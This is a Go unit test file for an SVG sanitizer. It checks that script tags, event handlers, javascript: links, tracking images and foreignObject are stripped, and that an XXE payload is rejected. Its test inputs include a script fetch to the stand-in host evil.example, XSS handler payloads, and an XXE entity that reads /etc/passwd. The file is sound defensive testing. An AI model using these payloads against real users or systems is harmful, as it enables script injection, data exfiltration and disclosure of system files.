package cleandoc

import (
	"bytes"
	"strings"
	"testing"
)

func TestSanitizeSVGRemovesScriptsHandlersAndBeacons(t *testing.T) {
	dirty := []byte(`<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)">
  <script>fetch("https://evil.example/steal")</script>
  <image href="https://tracker.example/pixel.png" width="10" height="10"/>
  <a href="javascript:alert(2)"><rect width="100" height="40" fill="#38bdf8" onclick="pwn()"/></a>
  <foreignObject width="50" height="50"><div>trap</div></foreignObject>
</svg>`)

	cleaned, rep, err := SanitizeSVG(dirty)
	if err != nil {
		t.Fatalf("SanitizeSVG failed: %v", err)
	}
	if rep.RiskLevel != "critical" || !rep.CleanVerified || len(rep.Findings) < 4 {
		t.Fatalf("expected critical sanitized report, got %+v", rep)
	}
	out := string(cleaned)
	for _, banned := range []string{"<script", "onload", "onclick", "javascript:", "tracker.example", "foreignObject"} {
		if strings.Contains(strings.ToLower(out), strings.ToLower(banned)) {
			t.Fatalf("expected sanitized SVG not to contain %q; got:\n%s", banned, out)
		}
	}
	if !bytes.Contains(cleaned, []byte("<rect")) {
		t.Fatal("expected benign <rect> shape to remain intact")
	}
}

func TestSanitizeSVGRejectsXXE(t *testing.T) {
	xxe := []byte(`<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg>&xxe;</svg>`)
	if _, _, err := SanitizeSVG(xxe); err == nil {
		t.Fatal("expected XXE DTD SVG payload to be rejected")
	}
}
